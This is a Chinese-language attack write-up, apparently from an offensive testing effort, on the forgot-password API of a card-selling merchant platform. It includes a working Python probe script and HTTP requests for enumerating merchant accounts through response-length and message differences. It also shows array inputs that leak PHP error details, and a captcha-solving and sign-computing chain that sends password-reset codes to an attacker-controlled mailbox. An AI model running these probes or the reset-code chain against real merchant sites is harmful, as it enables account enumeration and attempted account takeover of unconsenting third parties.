# 秋风发卡系 merchantApi /user/forget：存在性 oracle + 报错泄露，但免改密接管链封死

> 本条目主体是**负面情报**（别再走 email 码改密这条链），同时沉淀两个可直接复用的正向判据：商户账号存在性 oracle、数组入参的类型校验缺口。

## 0. 结论

对 qfcc99 类秋风发卡商家端：

**封死**：`/merchantApi/email/send`（event=forget）能把重置码投递到**请求体指定邮箱**（与账号绑定邮箱无关），但 `/merchantApi/user/forget` 只消费 `mobile_code`，`email_code` 传空 / 传错 / 传数组均不产生任何分支差异。本实例 `register_type=email`（前端只渲染 email_code 输入框、mobile_code 恒为空）⇒ 找回密码对任何商家都不可能成功，属功能性缺陷。

**可用**：该端点零凭据可达（无 Cookie / 无 ticket / 无 Referer，无频控），四种明文文案构成稳定的商户账号存在性 oracle，且校验顺序被完整暴露：查用户 → 两次密码一致性 → 密码长度 → 验证码。

**泄露**：`password` 传数组触发未捕获 TypeError，HTTP 500 回显 PHP 内部函数签名（`strlen()`），证明入参未做类型校验即进入字符串处理链。

## 1. 前置条件

- 零账号、零 Cookie、零 Merchant-Token。可先 `GET /shop/` 取一个匿名 PHPSESSID，仅为让后续 POST 落在同一会话，**不是鉴权要求**。
- 必须直连：`requests.Session(trust_env=False, proxies={})` 或 `curl --noproxy '*'`。走平台 mitm 代理该域 TLS EOF，会得到全阴性假结论。
- 串行提交，间隔 ≥3s。
- 需要一个候选商户用户名（随便猜一个不存在的作为阴性基线）。

## 2. 请求形态

```http
POST /merchantApi/user/forget HTTP/1.1
Host: <target>
Content-Type: application/json

{
  "username": "<候选商户名>",
  "mobile_code": "",
  "email_code": "000000",
  "password": "ArkProbe1!",
  "repeat_password": "ArkProbe2!"
}
```

## 3. 存在性 oracle：四分判据

| HTTP | 字节 | msg | 判定 |
|---|---|---|---|
| 200 | 67B | `用户名不存在` | 该商户**不存在** |
| 200 | 76B | `两次密码输入不相同` | 该商户**存在**，长度已过、一致性未过 |
| 200 | 71B | `密码不能少于6位` | 该商户**存在**，长度校验未过 |
| 200 | 73B | `手机验证码不正确` | 该商户**存在**，前面全过，卡在 mobile_code |
| 500 | 49B | `Array to string conversion`（`code:2`） | `mobile_code` 传数组（证明该字段被当字符串消费） |
| 500 | 90B | `strlen(): Argument #1 ($string) must be of type string, array given` | `password` 传数组（未捕获 TypeError，回显函数签名） |

> 判据只认上表的**字节数 + msg 文案**。不要与 adminApi 的 78/83/92B、merchantApi login 的 76/81B 混用。

**判据核心在于校验顺序**：服务端先查用户是否存在，再看两次密码是否一致，再看长度，最后才验验证码。所以只要把 `password != repeat_password` 且长度合法，就能在不触碰验证码、不做任何破坏性操作的前提下判定账号是否存在。

## 4. 复现步骤（Python）

```python
import requests, hashlib, time

H = "https://<target>"
U = "/merchantApi/user/forget"
s = requests.Session(); s.trust_env = False; s.verify = False

def probe(username, pw="ArkProbe1!", rp="ArkProbe2!", mc="", ec="000000"):
    body = {"username": username, "mobile_code": mc,
            "email_code": ec, "password": pw, "repeat_password": rp}
    r = s.post(H + U, json=body, timeout=20)
    b = r.content
    print(f"{username:24s} {r.status_code} {len(b):4d}B md5={hashlib.md5(b).hexdigest()[:8]} {b.decode('utf-8','replace')}")
    time.sleep(3.2)

probe("zz_noexist_q7w2")                     # 67B 用户名不存在
probe("<已知注册商户>")                        # 76B 两次密码输入不相同
probe("<已知注册商户>", pw="1", rp="2")        # 71B 密码不能少于6位
probe("<已知注册商户>", pw="ArkProbe1!", rp="ArkProbe1!")   # 73B 手机验证码不正确
probe("<已知注册商户>", pw=["ArkProbe1"], rp=["ArkProbe2"])  # 500/90B strlen TypeError
```

## 5. 阴性对照：如何证明 email_code 根本没被消费

通用手法——**把可疑字段传数组**。若服务端真拿它做字符串比较，PHP 必抛 `Array to string conversion`；若无异常，说明该字段从未进入字符串上下文。

```json
{"username":"<已知注册商户>","mobile_code":"","email_code":["000000"],
 "password":"ArkProbe1!","repeat_password":"ArkProbe2!"}
```

→ 仍 `200 / 73B 手机验证码不正确`（取值、类型均无影响）⇒ `email_code` 完全不参与。

## 6. 发码端组合链与它为什么闭环不了

发码端确实可以匿名取票并投码：

1. `POST /merchantApi/Common/captchaStart {}` → 回显 `img_url` / `check_url` / 服务端出口 `ip`
2. 取图 → ddddocr 识码 → `sign = MD5(MD5(code + ip) + "JING")` → `POST check_url` → 拿一次性 `ticket`
3. `POST /merchantApi/email/send {"event":"forget","username":"<商户>","email":"<自控邮箱>","ticket":"<ticket>"}` → `200 / 61B 发送成功`，自控邮箱**确实收到** 6 位重置码

但 `/user/forget` 不消费 `email_code`；而提交端在验证码之前先做密码一致性 / 长度校验，非破坏性探测（pw≠rp）根本到不了验证码分支。真码 + 相同合法口令这一发会**真实改口令**，非授权验证不应执行——末跳留待以自建账号验证。

## 7. 失败时的常见原因

- **全阴性 / TLS EOF / 连接重置**：走了 mitm 代理。必须 `--noproxy '*'` / `trust_env=False`。
- **判据对不上**：可能是另一族接口（adminApi / merchantApi login），字节数不同；先跑 4 发基线校准。
- **想从 73B 再往下推进**：需要真的 mobile_code，本实例是 email 注册型，mobile_code 无法获取 —— 这条路本来就是封死的。
- **拿到 200 就以为能改密**：不会。四作文案都是拒绝分支，没有任何一发会返回 `code:1`。

## 8. 证伪条件

- 若换随机用户名同样返回「两次密码输入不相同」/「手机验证码不正确」（不按用户存在性分叉）→ oracle 不成立。
- 若同一 username 的响应在重复请求间文案漂移 → 判据不成立。
- 若 password 传数组返回 200 而非 500 → 类型校验已补，报错泄露条目不成立。

## 9. 影响边界

未取得任何商家会话，未读取订单/兑换凭证/钱包数据，未修改任何账号口令。可交付价值为：零凭据商户账号枚举（可配合 email/send 把 forget 码投向自控邮箱，但因服务端字段错配无法闭环）+ 数组入参报错泄露后端框架与函数调用位置。